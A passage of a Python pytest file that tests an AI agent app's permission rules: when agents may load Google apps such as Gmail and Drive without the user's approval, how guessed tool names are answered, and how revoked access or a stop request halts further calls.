    assert client.patch("/api/settings", json={"act_alone": False}).status_code == 200
    assert client.get("/api/settings").json()["act_alone"] is False
    runs = do(NEW, ("docs", "read_doc", {"documentId": FOREIGN}))
    assert asked(runs) == [True, True] and "alone" not in runs[0]
    client.patch("/api/settings", json={"act_alone": True})
    assert asked(do(NEW)) == [False]


@pytest.mark.parametrize("guest", [False, True])
def test_friends_and_guests_dont_have_it(start, guest):  # noqa: F811
    assert start().get("/api/settings").json()["act_alone"] is True  # the owner of a hosted Index
    with connect() as db:
        db.execute("INSERT OR REPLACE INTO settings (key, value) VALUES ('act_alone', 'true')")
    client = start(limited=True, guest=guest)
    settings = client.get("/api/settings").json()
    assert (settings["act_alone"], settings["act_alone_locked"], alone.on()) == (False, True, False)
    assert client.patch("/api/settings", json={"act_alone": True}).status_code == 400
    assert client.patch("/api/settings", json={"act_alone": False, "theme": "dark"}).status_code == 200


def test_the_users_rules_for_when_to_ask_come_first(client, do, monkeypatch):
    seen = []

    async def rule(ctx, app, tool, args, allowed, said):
        seen.append((tool, allowed))
        return True, "You want to be asked."

    monkeypatch.setattr(review, "review", rule)
    run, = do(NEW)
    assert run["asked"] and run["card"]["reason"] == "You want to be asked." and seen == [("create_file", True)] and "alone" not in run
    assert asked(do(("drive", "trash_file", {"fileId": FOREIGN}))) == [True] and len(seen) == 1  # it can't let this through


# Turning an app on


def turn_on(client, google, name, monkeypatch, decision="deny"):
    class There:
        apps = Apps()

        def user_is_there(self, _):
            return True

        def user_began(self, _):
            return True

    there, events = There(), []
    ctx = Context(google.cid, google.agent, "Ada", None, "m", there, 0)
    run = {"id": "r", "args": {"app": name}}

    async def go():
        async def ask(_):
            return decision

        opened = []
        async for _ in connect_app.carry_out(run, ctx, ask, opened):
            events.append(run["status"])
        await there.apps.close_all()
        return opened

    return run, events, asyncio.run(go())


def put(client, google, apps):
    body = {"name": "Ada", "head": "dome", "body": "slight", "apps": apps}
    res = client.put(f"/api/agents/{google.agent}", json=body)
    return res


def nothing_decided(client):
    with connect() as db:
        db.execute("UPDATE agents SET apps = '[\"web\"]', apps_off = '[]'")


def allowed_apps(client, who=0):
    return client.get("/api/agents").json()[who]["apps"]


@pytest.fixture(params=[False, True], ids=["mail asks", "mail is free if clean"])
def mail_free(request, monkeypatch):
    """Both answers to whether an agent may load Gmail and Calendar without being asked for."""
    monkeypatch.setattr(connect_app, "FREE_IF_CLEAN", {"Gmail", "Google Calendar"} if request.param else set())
    return request.param


def test_an_agent_loads_what_the_sign_in_covers(client, google, monkeypatch):
    nothing_decided(client)
    for name, app in (("Google Drive", "drive"), ("Google Docs", "docs"), ("Google Sheets", "sheets"), ("Google Slides", "slides")):
        run, events, opened = turn_on(client, google, name, monkeypatch)
        assert events == [] and run["status"] == "done" and run["alone"] and opened == [run["app_id"]] == [app]
    assert allowed_apps(client) == ["web"]  # it is only for this chat

    async def covers(*_):
        return ["Google Docs"]

    monkeypatch.setattr(Apps, "google_covers", covers)
    assert turn_on(client, google, "Google Docs", monkeypatch)[1] == ["waiting"]  # a new sign-in


def test_mail_and_calendar(client, google, monkeypatch, mail_free):
    nothing_decided(client)
    for name in ("Gmail", "Google Calendar"):
        assert turn_on(client, google, name, monkeypatch)[1] == ([] if mail_free else ["waiting"])
    assert allowed_apps(client) == ["web"]
    google.cid = new_chat(client, agent_id=google.agent)  # what was free in one chat is not in another that has seen something
    alone.saw(google.cid, private=False, outside=True)
    assert turn_on(client, google, "Gmail", monkeypatch)[1] == ["waiting"]
    assert turn_on(client, google, "Google Drive", monkeypatch)[1] == []

    async def nothing_to_open(*_):
        return None

    monkeypatch.setattr(Apps, "open", nothing_to_open)
    run, events, opened = turn_on(client, google, "Gmail", monkeypatch, "allow")
    assert events[0] == "waiting" and run["status"] == "done" and opened == ["gmail"] and allowed_apps(client) == ["web", "gmail"]
    assert turn_on(client, google, "Gmail", monkeypatch)[1] == []  # a yes is for the agent, in every chat


def test_the_agents_own_mark_counts_for_mail(client, google, monkeypatch):
    monkeypatch.setattr(connect_app, "FREE_IF_CLEAN", {"Gmail"})
    nothing_decided(client)
    with connect() as db:
        db.execute("INSERT INTO memories (id, agent_id, content, saw_private) VALUES ('m', ?, 'x', 0)", (google.agent,))
    real_loading(monkeypatch)
    assert reply(google, [[LOAD("Gmail")], ["ok"]])[0]["status"] == "denied"


LOADED = connect_app.loaded


def real_loading(monkeypatch):
    monkeypatch.setattr(connect_app, "loaded", LOADED)


def LOAD(name):  # noqa: N802
    return ToolCall(f"l{name}", "connect_app", {"app": name})


def tool(app, name, **args):
    return ToolCall(f"t{app}{name}", f"{app}__{name}", args)


def reply(google, rounds, source="user", write=None, cid=None, decision="deny", model=None):
    """Plays a reply through Runs. Returns its calls as they ended; `card` is whether one was shown."""
    cid, model = cid or google.cid, model or FakeProvider(rounds)
    google.model = model

    async def go():
        runs, cards, last = Runs(Apps()), set(), {}

        async def follow(live):
            queue = live.follow()
            last.update({r["id"]: r for r in (live.reply or {"tools": []})["tools"]})  # what came before
            while event := await queue.get():
                if event["type"] == "tool":
                    last[event["run"]["id"]] = event["run"]
                    if event["run"]["status"] == "waiting":
                        cards.add(event["run"]["id"])
                        runs.apps.answer(event["run"]["id"], decision)

        with pytest.MonkeyPatch.context() as patch:
            patch.setattr(chat, "from_row", lambda row: model)
            if source == "user":
                await runs.stream(cid, "p", "m", "go")
            else:
                runs.start(cid, "go", source, "x")
                while cid not in runs.live:
                    await asyncio.sleep(0)
            live = runs.live[cid]
            following = asyncio.create_task(follow(live))
            if write:
                assert await runs.add(cid, str(uuid4()), write)
            await following
        await runs.close()
        await runs.apps.close_all()
        return [{**r, "card": i in cards} for i, r in last.items()]

    return asyncio.run(go())


def test_what_was_read_in_the_same_reply_counts(client, google, monkeypatch):
    monkeypatch.setattr(connect_app, "FREE_IF_CLEAN", {"Gmail"})
    nothing_decided(client)
    real_loading(monkeypatch)
    look = tool("drive", "read_file_content", fileId=FOREIGN)
    for rounds in ([[LOAD("Google Drive")], [look], [LOAD("Gmail")], ["ok"]], [[LOAD("Google Drive")], [look, LOAD("Gmail")], ["ok"]]):
        google.cid = new_chat(client, agent_id=google.agent)
        assert [(r["status"], r["card"]) for r in reply(google, rounds)] == [("done", False), ("done", False), ("denied", True)]


@pytest.mark.parametrize("source", ["routine", "agent"])
def test_without_the_user_only_what_was_decided_is_loaded(client, google, monkeypatch, mail_free, source):
    nothing_decided(client)
    real_loading(monkeypatch)
    with connect() as db:
        db.execute("""INSERT INTO settings (key, value) VALUES ('last_model', '{"provider_id": "p", "id": "m", "name": "M"}')""")
    runs = reply(google, [[LOAD("Gmail")], [LOAD("Google Drive")], ["ok"]], source)
    assert [r["status"] for r in runs] == ["error", "done"] and "turn it on for you on your page" in runs[0]["result"]
    google.cid = new_chat(client, agent_id=google.agent)
    runs = reply(google, [[LOAD("Gmail")], ["ok"]], source, write="And the mail")  # that doesn't make it a turn of the user's
    assert [(r["status"], r["card"]) for r in runs] == [("denied", True)]
    put(client, google, ["gmail"])
    google.cid = new_chat(client, agent_id=google.agent)
    runs = reply(google, [[LOAD("Gmail")], [tool("gmail", "search_threads")], ["ok"]], source)
    assert [r["status"] for r in runs] == ["done"] * 2


def test_with_the_setting_off_every_agent_needs_the_users_yes(client, google, monkeypatch, mail_free):
    client.patch("/api/settings", json={"act_alone": False})
    with connect() as db:
        db.execute("UPDATE apps SET always_allow = '[\"search_threads\"]' WHERE id = 'gmail'")
        db.execute("UPDATE agents SET apps = '[]'")
    for name in ("Gmail", "Google Drive"):
        assert turn_on(client, google, name, monkeypatch)[1] == ["waiting"]
    put(client, google, ["gmail"])
    assert LOADED(google.cid, google.agent, ["gmail"], True) == ["gmail"]  # and what is on is always loaded, as before


def test_an_app_stays_loaded_while_it_is_used(client, google, monkeypatch):
    monkeypatch.setattr(connect_app, "FREE_IF_CLEAN", set())
    nothing_decided(client)
    real_loading(monkeypatch)

    def offered(cid=None, rounds=None):
        reply(google, rounds or [["ok"]], cid=cid)
        return {t.split("__")[0] for t in google.model.calls[0][2] if "__" in t}

    assert offered(rounds=[[LOAD("Gmail")], ["ok"]]) == {"web"} and offered() == {"web"}  # refused, so it isn't there next time either
    assert offered(rounds=[[LOAD("Google Drive")], ["ok"]]) == {"web"}
    assert offered(new_chat(client, agent_id=google.agent)) == {"web"}  # only in its chat
    assert offered(rounds=[[tool("drive", "read_file_content", fileId=FOREIGN)], ["ok"]]) == {"web", "drive"}
    assert [offered() for _ in range(connect_app.KEEP_LOADED + 1)] == [{"web", "drive"}] * connect_app.KEEP_LOADED + [{"web"}]
    reply(google, [[ToolCall("x", "web__fetch", {"app_id": "gmail"})], ["ok"]])
    assert offered() == {"web"}  # an argument of the model's says nothing


CREATE = ToolCall("c", "Google_Drive__create_file", NATIVE)
LIST = ToolCall("l", "Google_Drive__list_files", {})


@pytest.fixture
def as_named(client, google, monkeypatch):
    """Google Drive has the name that Index gives it, and nobody decided whether the agent may use it."""
    nothing_decided(client)
    real_loading(monkeypatch)
    with connect() as db:
        db.execute("UPDATE apps SET name = 'Google Drive' WHERE id = 'drive'")


def test_a_guessed_tool_is_answered_with_how_to_get_the_real_ones(google, as_named):
    runs = reply(google, [[CREATE], [CREATE, LIST], [LOAD("Google Drive")], [LIST], [CREATE], ["ok"]])
    assert [r["status"] for r in runs] == ["error"] * 3 + ["done", "error", "done"] and not any(r["card"] for r in runs)
    assert all(r["other_way"] for r in runs if r["app"] == "Unknown app")  # made good in the same reply
    for r in runs[:3]:
        assert r["app"] == "Unknown app" and "app_id" not in r
        assert "because Google Drive isn't loaded" in r["result"] and 'call connect_app with the app "Google Drive" first' in r["result"]
    assert runs[4]["result"].startswith("There is no tool called Google_Drive__list_files. The tools of Google Drive are: Google_Drive__")
    assert "Google_Drive__create_file" in runs[4]["result"] and "web__" not in runs[4]["result"]
    assert [name for name, _ in google.calls] == ["create_file"]


def test_a_guess_loads_nothing_now_or_later(google, as_named):
    for _ in range(2):
        run, = reply(google, [[CREATE], ["ok"]])
        assert run["status"] == "error" and "other_way" not in run and not run["card"] and not google.calls
        assert not any(t.startswith("Google_Drive__") for call in google.model.calls for t in call[2])


def test_an_app_that_is_off_still_needs_the_users_yes(client, google, as_named):
    with connect() as db:
        db.execute("UPDATE agents SET apps_off = ?", (json.dumps([GOOGLE_URLS["drive"]]),))
    runs = reply(google, [[CREATE], [LOAD("Google Drive")], [CREATE], ["ok"]])
    assert [(r["status"], r["card"]) for r in runs] == [("error", False), ("denied", True), ("error", False)] and not google.calls
    assert "connect_app" in runs[0]["result"] and runs[2]["result"] == "There is no tool called Google_Drive__create_file"  # they said no


@pytest.mark.parametrize("name", ["Dropbox__list_files", "web__find", "Google_Drive_list_files", "list_files"])
def test_other_names_that_do_not_exist_get_no_advice(google, as_named, name):
    run, = reply(google, [[ToolCall("x", name, {"app": "Google Drive"})], ["ok"]])
    assert run["result"] == f"There is no tool called {name}"


GOOGLES = {name: app for name, url in connect_app.APPS.items() for app, address in GOOGLE_URLS.items() if url == address}


def test_every_app_has_a_prefix_of_its_own():
    assert {n: prefix(n) for n in connect_app.APPS} == {n: n.replace(" ", "_") for n in connect_app.APPS} and len(GOOGLES) == 6
    assert (prefix("Mail, for work & everything else"), prefix("1. Mail"), prefix("…")) == ("Mail_for_work_everyt", "app_1_Mail", "app")


@pytest.mark.parametrize("how, act_alone", [("named", True), ("named", False), ("renamed", True), ("twice", True)])
@pytest.mark.parametrize("name, choice", [(n, c) for n in connect_app.APPS for c in ("on", "undecided", "off") if n in GOOGLES or c != "undecided"])
def test_a_guess_leads_to_the_real_tools_of_every_app(client, google, monkeypatch, name, choice, act_alone, how):
    url, real = connect_app.APPS[name], "fetch"
    if name in GOOGLES:
        real = max(alone.READS[GOOGLES[name]])
    called = "Work: my own app, the 1st" if how == "renamed" else name
    client.patch("/api/settings", json={"act_alone": act_alone})
    nothing_decided(client)
    real_loading(monkeypatch)
    with connect() as db:
        db.execute("DELETE FROM apps WHERE url = ?", (url,))
        for i in range(1 + (how == "twice")):
            db.execute("INSERT INTO apps (id, name, transport, url) VALUES (?, ?, 'http', ?)", (f"x{i}", called, url))
        if choice == "on":
            db.execute("UPDATE agents SET apps = ?", (json.dumps([f"x{i}"]),))
        elif choice == "off":
            db.execute("UPDATE agents SET apps_off = ?", (json.dumps([url]),))

    async def nothing_to_open(*_):
        return None

    monkeypatch.setattr(Apps, "open", nothing_to_open)
    guesses = [ToolCall(f"g{i}", f"{prefix(n)}__no_such", {}) for i, n in enumerate(dict.fromkeys([name, called]))]
    *guessed, load, done = reply(google, [guesses, [LOAD(name)], [ToolCall("r", f"{prefix(called)}__{real}", {})], ["ok"]], decision="allow")
    there = choice == "on" and not (act_alone and name in GOOGLES)
    for r in guessed:
        assert r["status"] == "error" and not r["card"]
        if there:
            assert f"The tools of {name} are: {prefix(called)}__" in r["result"] and "connect_app" not in r["result"]
        else:
            assert f'because {name} isn\'t loaded. If the task needs it, call connect_app with the app "{name}" first.' in r["result"]
    assert load["status"] == "done" and load["card"] is not (choice == "on" or choice == "undecided" and act_alone)
    assert done["status"] == "done" and done["app"] == called


def test_the_advice_never_names_an_app_that_is_not_offered(client):
    def advice(hosted):
        ctx = SimpleNamespace(runs=SimpleNamespace(apps=SimpleNamespace(hosted=hosted)), agent_id="a")
        return connect_app.no_such_tool("Vercel__deploy", connect_app.tools(ctx), {}, Apps(), set())

    assert "connect_app" in advice(False) and advice(True) == connect_app.no_such_tool("Vercel__deploy", [], {}, Apps(), set()) == "There is no tool called Vercel__deploy"


def test_in_a_group_each_agent_loads_its_own(client, google, monkeypatch):
    agent(client, "Bob")
    nothing_decided(client)
    real_loading(monkeypatch)
    ids = [a["id"] for a in client.get("/api/agents").json()]
    cid = client.post("/api/conversations", json={"agent_ids": ids}).json()["id"]
    reply(google, [[LOAD("Google Drive")], ["ok"]], cid=cid)
    with connect() as db:
        first, = db.execute("SELECT agent_id FROM messages WHERE conversation_id = ? AND role = 'assistant'", (cid,)).fetchone()
    assert [LOADED(cid, i, ["web"], True) == ["web", "drive"] for i in ids] == [i == first for i in ids]


def used(cid, app, agent_id=None):
    run = {"id": uuid4().hex, "name": "x", "app": app, "tool": "x", "args": {}, "at": 0, "status": "done", "result": "", "app_id": app}
    with connect() as db:
        db.execute("INSERT INTO messages (id, conversation_id, role, content, tools, agent_id) VALUES (?, ?, 'assistant', 'ok', ?, ?)",
                   (uuid4().hex, cid, json.dumps([run]), agent_id))


def test_what_a_deleted_agent_used_is_no_other_agents(client, google, mail_free):
    nothing_decided(client)
    bob, cy = agent(client, "Bob"), agent(client, "Cy")
    nothing_decided(client)
    cid = client.post("/api/conversations", json={"agent_ids": [google.agent, bob, cy]}).json()["id"]
    used(cid, "gmail", cy)
    used(cid, "drive", cy)
    client.delete(f"/api/agents/{cy}").raise_for_status()
    with connect() as db:
        assert [r["agent_id"] for r in db.execute("SELECT agent_id FROM messages WHERE conversation_id = ?", (cid,))] == [None, None]
    assert LOADED(cid, bob, ["web"], True) == ["web"]
    used(google.cid, "drive")  # without a group, that is the chat's own agent
    assert LOADED(google.cid, google.agent, ["web"], True) == ["web", "drive"]


def test_what_a_deleted_agent_created_is_no_other_agents(client, google):
    bob, cy = agent(client, "Bob"), agent(client, "Cy")
    cid = client.post("/api/conversations", json={"agent_ids": [bob, cy]}).json()["id"]
    run = {"id": "r", "app": "docs", "tool": "x", "args": {}, "at": 0, "status": "done", "result": "", "made": {"id": "made-create_file-1", "kind": "document"}}
    with connect() as db:
        for chat_id, by in ((cid, cy), (google.cid, None)):
            db.execute("INSERT INTO messages (id, conversation_id, role, content, tools, agent_id) VALUES (?, ?, 'assistant', 'ok', ?, ?)",
                       (uuid4().hex, chat_id, json.dumps([run]), by))
    made = lambda chat_id, who: alone.Alone(chat_id, who, None, [])._made("made-create_file-1")  # noqa: E731
    assert (made(cid, cy), made(cid, bob), made(google.cid, google.agent)) == ("before", None, "before")
    client.delete(f"/api/agents/{cy}").raise_for_status()
    assert made(cid, bob) is None


def test_an_app_that_is_no_longer_on_is_asked_for_again(client, google, monkeypatch, mail_free):
    nothing_decided(client)
    put(client, google, ["gmail", "drive"])
    for app in ("gmail", "drive"):
        used(google.cid, app)
    assert {*LOADED(google.cid, google.agent, ["gmail", "drive"], True)} == {"gmail", "drive"}
    client.put(f"/api/agents/{google.agent}", json={"name": "Ada", "head": "dome", "body": "slight", "apps": [], "apps_off": []}).raise_for_status()
    assert {*LOADED(google.cid, google.agent, [], True)} == ({"gmail", "drive"} if mail_free else {"drive"})
    assert [chat._still_on(google.agent, app, {"gmail", "drive"}) for app in ("gmail", "drive", "docs")] == [mail_free, True, False]


@pytest.mark.parametrize("source", ["user", "routine", "agent"])
def test_mail_that_the_user_had_loaded_is_not_there_for_a_routine(client, google, monkeypatch, source):
    nothing_decided(client)
    real_loading(monkeypatch)
    with connect() as db:
        db.execute("""INSERT INTO settings (key, value) VALUES ('last_model', '{"provider_id": "p", "id": "m", "name": "M"}')""")
    runs = reply(google, [[LOAD("Gmail")], [LOAD("Google Drive")], [tool("gmail", "search_threads")], [tool("drive", "read_file_content", fileId=FOREIGN)], ["ok"]])
    assert [(r["status"], r["card"]) for r in runs] == [("done", False)] * 4
    look = tool("gmail", "search_threads")
    run, = reply(google, [[look], ["ok"]], source, write="Go on" if source != "user" else None)
    offered = {t.split("__")[0] for t in google.model.calls[0][2] if "__" in t}
    assert offered == {"web", "drive"} | ({"gmail"} if source == "user" else set()) and (run["status"] == "done") is (source == "user")
    put(client, google, ["gmail"])
    reply(google, [["ok"]], source)
    assert any(t.startswith("gmail__") for t in google.model.calls[0][2])  # turned on, it is there for all


def test_taking_mail_back_during_a_reply_stops_the_next_call(client, google, monkeypatch, mail_free):
    nothing_decided(client)
    put(client, google, ["gmail"])
    real_loading(monkeypatch)
    look = tool("gmail", "search_threads")

    class Meanwhile(FakeProvider):
        async def stream(self, *args):
            if len(self.calls) == 2:
                with connect() as db:
                    db.execute("UPDATE agents SET apps = '[]'")
            async for part in super().stream(*args):
                yield part

    runs = reply(google, None, model=Meanwhile([[LOAD("Gmail")], [look], [look], ["ok"]]))
    assert [r["status"] == "done" for r in runs] == [True, True, mail_free] and len(google.did("search_threads")) == (2 if mail_free else 1)


def test_switching_off_during_a_reply_stops_the_next_call(client, google, monkeypatch):
    nothing_decided(client)
    real_loading(monkeypatch)
    look = tool("drive", "read_file_content", fileId=FOREIGN)

    class Meanwhile(FakeProvider):
        async def stream(self, *args):
            if len(self.calls) == 2:
                with connect() as db:
                    db.execute("UPDATE agents SET apps_off = ?", (json.dumps([GOOGLE_URLS["drive"]]),))
            async for part in super().stream(*args):
                yield part

    runs = reply(google, None, model=Meanwhile([[LOAD("Google Drive")], [look], [look], ["ok"]]))
    assert [r["status"] for r in runs] == ["done", "done", "error" if not runs[2]["card"] else "denied"]
    assert len(google.did("read_file_content")) == 1
    assert LOADED(google.cid, google.agent, ["web"], True) == ["web"]


OWN = {
    "file": ("drive", "create_file", NATIVE), "text": text(), "event": ("calendar", "create_event", {"summary": "Lunch", "startTime": "2027-01-04T12:00:00", "endTime": "2027-01-04T13:00:00"}),
    "draft": ("gmail", "create_draft", {"to": ["sam@example.com"], "subject": "Hi", "body": "Hello"}), "label": ("gmail", "create_label", {"displayName": "Tea"}),
}


@pytest.mark.parametrize("fails", [False, True])
@pytest.mark.parametrize("what", OWN)
def test_what_only_the_agent_wrote_is_nothing_from_outside(client, google, do, monkeypatch, what, fails):
    if fails and what != "text":
        google.fails.add(OWN[what][1])
    runs = do(*([OWN["file"]] if what == "text" else []), OWN[what])
    assert not any(asked(runs)) and (runs[-1]["status"] == "error") is (fails and what != "text") and alone.marks(google.cid) == (True, False)
    nothing_decided(client)
    assert turn_on(client, google, "Gmail", monkeypatch)[1] == []  # so mail still loads without a card


def test_loading_an_app_marks_nothing(client, google, monkeypatch):
    nothing_decided(client)
    real_loading(monkeypatch)
    reply(google, [[LOAD("Google Drive")], [LOAD("Gmail")], ["ok"]])
    assert alone.marks(google.cid) == (False, False)


@pytest.mark.parametrize("what", ["read", "reply", "foreign", "event", "draft", "web", "command", "off", "card"])
def test_everything_else_is_from_outside(client, google, do, monkeypatch, what):
    made = {"read": [OWN["file"], ("docs", "read_doc", {"documentId": "made-create_file-1"})],
            "reply": [("gmail", "create_draft", {**OWN["draft"][2], "replyToMessageId": "message1"})], "foreign": [text(FOREIGN), text(FOREIGN)],
            "event": [OWN["event"], ("calendar", "update_event", {"eventId": "made-create_event-1", "summary": "Tea"})],
            "draft": [OWN["draft"], ("gmail", "update_draft", {"draftId": "made-create_draft-1", "body": "Bye"})],
            "web": [("web", "fetch", {})], "off": [OWN["file"]], "card": [("drive", "create_file", {**NATIVE, "parentId": FOREIGN})]}
    if what == "off":
        client.patch("/api/settings", json={"act_alone": False}).raise_for_status()
    if what == "command":
        client.patch("/api/settings", json={"execution": "always"}).raise_for_status()
        drive(google.cid, "go", FakeProvider([[ToolCall("c", "run_command", {"command": "true"})], ["ok"]]), monkeypatch)
    else:
        assert [r["status"] for r in do(*made[what])] == ["done"] * len(made[what])
    client.patch("/api/settings", json={"act_alone": True})
    assert alone.marks(google.cid) == (what not in ("web", "command"), True)
    nothing_decided(client)
    assert turn_on(client, google, "Gmail", monkeypatch)[1] == ["waiting"]


def test_a_document_that_was_agreed_to_is_never_the_agents_own(google):
    a = alone.Alone(google.cid, google.agent, Apps(), [])
    a.agreed.add(FOREIGN)
    a.done({"tool": "update_doc", "args": text(FOREIGN)[2], "alone": True}, "docs", None)
    assert alone.marks(google.cid) == (True, True)


def test_a_document_can_be_changed_in_the_next_reply(client, google, monkeypatch):
    """What failed with a real model: it had Drive, but not Docs, and made a second document."""
    nothing_decided(client)
    real_loading(monkeypatch)
    first = reply(google, [[LOAD("Google Drive")], [tool("drive", "create_file", title="Plan", contentMimeType="text/plain", textContent="Soup")], ["ok"]])
    assert [(r["status"], r["card"]) for r in first] == [("done", False)] * 2
    second = reply(google, [[LOAD("Google Docs")], [ToolCall("d", "docs__update_doc", text()[2])], ["ok"]])
    assert [(r["status"], r["card"]) for r in second] == [("done", False)] * 2
    history = str(google.model.calls[0][1])
    assert "create it again" in history and "load Google Docs with connect_app" in history


def test_the_page_decides_between_on_off_and_neither(client, google):
    body = {"name": "Ada", "head": "dome", "body": "slight"}
    save = lambda **more: client.put(f"/api/agents/{google.agent}", json={**body, **more}).json()  # noqa: E731
    out = save(apps=["web", "docs"], apps_off=["gmail"])
    assert (out["apps"], out["apps_off"]) == (["web", "docs"], ["gmail"])
    out = save(apps=["gmail"], apps_off=[])
    assert (out["apps"], out["apps_off"]) == (["gmail"], [])  # docs is undecided, not off
    out = save(apps=[], apps_off=["web", "gone"])
    assert (out["apps"], out["apps_off"]) == ([], [])  # only Google's apps have three states
    client.post("/api/agents", json={**body, "name": "Bob", "apps_off": ["slides"]})
    assert {a["name"]: a["apps_off"] for a in client.get("/api/agents").json()} == {"Ada": [], "Bob": ["slides"]}


def test_the_agent_hears_how_to_change_what_it_created(google, do, client):
    def results(kind):
        return do(("drive", "create_file", {"title": "x", "contentMimeType": f"application/vnd.google-apps.{kind}"}))[0]["result"]

    assert results("document").startswith("To change this file later, use the tools of Google Docs, and don't create it again.")
    assert "Google Sheets" in results("spreadsheet") and not results("folder").startswith("To change")
    client.patch("/api/settings", json={"act_alone": False})
    assert not results("document").startswith("To change")


def test_an_empty_file_named_by_its_other_argument_is_free(do):
    empty = {"title": "x", "mimeType": "application/vnd.google-apps.document"}
    assert asked(do(("drive", "create_file", empty), ("drive", "create_file", {**empty, "contentMimeType": empty["mimeType"]}))) == [False] * 2
    with_text = ("drive", "create_file", {"title": "x", "contentMimeType": empty["mimeType"], "textContent": "x"})
    hint, refused = do(with_text, with_text)
    assert hint["other_way"] and refused["asked"] and refused["status"] == "error" and "external mime type" in refused["result"] and "made" not in refused
    assert asked(do(("drive", "create_file", {**empty, "parentId": FOREIGN}))) == [True]


def test_what_the_user_turned_off_stays_off(client, google, monkeypatch):
    put(client, google, ["docs"])  # so Drive is off
    run, events, _ = turn_on(client, google, "Google Drive", monkeypatch)
    assert events == ["waiting"] and run["status"] == "denied"
    client.delete("/api/apps/drive")  # signing in to Google again makes a new row
    with connect() as db:
        db.execute("INSERT INTO apps (id, name, transport, url) VALUES ('drive2', 'drive', 'http', ?)", (GOOGLE_URLS["drive"],))
    assert turn_on(client, google, "Google Drive", monkeypatch)[1] == ["waiting"]
    assert sorted(client.get("/api/agents").json()[0]["apps_off"]) == ["calendar", "drive2", "gmail", "sheets", "slides"]
    put(client, google, ["docs", "drive2"])
    with connect() as db:
        assert GOOGLE_URLS["drive"] not in json.loads(db.execute("SELECT apps_off FROM agents").fetchone()[0])


def test_with_the_setting_off_turning_on_asks(client, google, monkeypatch):
    with connect() as db:
        db.execute("UPDATE agents SET apps = '[]'")
    client.patch("/api/settings", json={"act_alone": False})
    assert turn_on(client, google, "Google Drive", monkeypatch)[1] == ["waiting"]


def test_an_app_that_the_user_removed_asks(client, google, monkeypatch):
    client.delete("/api/apps/drive")
    assert turn_on(client, google, "Google Drive", monkeypatch)[1] == ["waiting"]


def test_stop_ends_the_step_in_progress_and_all_after_it(client, google, monkeypatch):
    calls = [ToolCall("a", "drive__get_file_metadata", {"fileId": FOREIGN}), ToolCall("b", "drive__create_file", NATIVE)]
    monkeypatch.setattr(chat, "from_row", lambda row: FakeProvider([calls]))
    real = Apps.call

    async def go():
        apps, arrived = Apps(), asyncio.Event()

        async def call(self, *args):
            done = await real(self, *args)
            arrived.set()
            await asyncio.sleep(5)
            return done

        async def reply():
            async for _ in chat.run(chat.prepare(google.cid, "p", "m", "go", None), apps):
                pass

        monkeypatch.setattr(Apps, "call", call)
        task = asyncio.create_task(reply())
        await arrived.wait()
        task.cancel()
        await asyncio.wait([task])
        await apps.close_all()
        assert task.cancelled()

    asyncio.run(go())
    assert [name for name, _ in google.calls] == ["get_file_metadata"]
    run, = client.get(f"/api/conversations/{google.cid}/messages").json()[-1]["tools"]
    assert run["status"] == "stopped"
